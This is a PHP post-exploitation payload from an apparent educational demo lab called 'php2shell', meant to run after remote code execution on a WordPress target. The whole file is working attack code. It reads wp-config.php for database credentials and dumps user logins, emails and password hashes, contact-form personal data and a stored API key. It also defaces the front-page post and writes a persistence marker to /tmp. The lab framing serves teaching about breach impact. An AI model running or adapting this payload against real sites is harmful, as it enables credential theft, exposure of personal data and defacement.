<?php
/**
 * php2shell impact payload — EDUCATIONAL, runs on OUR demo target only.
 *
 * This is the "what does the attacker actually get" artifact, executed after
 * the RCE at T0. Four steps, each one is a concrete loss for the site owner:
 *   1. arbitrary file read  -> wp-config.php (DB credentials in clear)
 *   2. database dump        -> accounts, emails, password hashes, contact
 *                              submissions (PII), secrets stored in options
 *   3. content modification -> visible defacement of the front page
 *   4. persistence          -> marker file written on the server
 * Every row dumped here is fabricated seed data (example domains only).
 */

header('Content-Type: text/plain');

echo "=== 1. arbitrary read: wp-config.php ===\n";
$cfg = @file_get_contents('/var/www/html/wp-config.php');
echo $cfg ? substr($cfg, 0, 400) . "\n[...]\n" : "read failed\n";

echo "\n=== 2. database dump (PII) ===\n";
$db = @new mysqli('db', 'wpdemo', 'demo-notsecret', 'wpdemo');
if ($db->connect_errno) {
    echo "db connect failed: {$db->connect_error}\n";
    exit(1);
}

$r = $db->query("SELECT user_login, user_email, user_pass FROM wp_users LIMIT 10");
echo "-- accounts (login / email / password HASH) --\n";
while ($row = $r->fetch_assoc()) {
    echo str_pad($row['user_login'], 14) . ' | ' . str_pad($row['user_email'], 28) . ' | ' . $row['user_pass'] . "\n";
}

if ($db->query("SHOW TABLES LIKE 'wp_demo_inquiries'")->num_rows) {
    $r = $db->query("SELECT name, email, phone, message FROM wp_demo_inquiries LIMIT 10");
    echo "\n-- contact-form submissions (PII) --\n";
    while ($row = $r->fetch_assoc()) {
        echo "{$row['name']} <{$row['email']}> tel={$row['phone']} : {$row['message']}\n";
    }
}

$r = $db->query("SELECT option_value FROM wp_options WHERE option_name='demo_stripe_key'");
if ($r && ($row = $r->fetch_assoc())) {
    echo "\n-- secret stored in options --\nAPI key: {$row['option_value']}\n";
}

echo "\n=== 3. content modification ===\n";
$db->query("UPDATE wp_posts SET post_title = '[DEFACED by php2shell demo] Who watches your uploads?' WHERE ID = 1");
$r = $db->query("SELECT post_title FROM wp_posts WHERE ID = 1");
echo "post #1 title is now: " . $r->fetch_assoc()['post_title'] . "\n";

echo "\n=== 4. persistence marker ===\n";
file_put_contents('/tmp/pwned-by-php2shell.txt',
    'demo target owned at ' . date('c') . ' by php2shell (educational lab)');
echo file_get_contents('/tmp/pwned-by-php2shell.txt') . "\n";

echo "\n=== impact summary: creds read, PII dumped, content defaced, marker written ===\n";
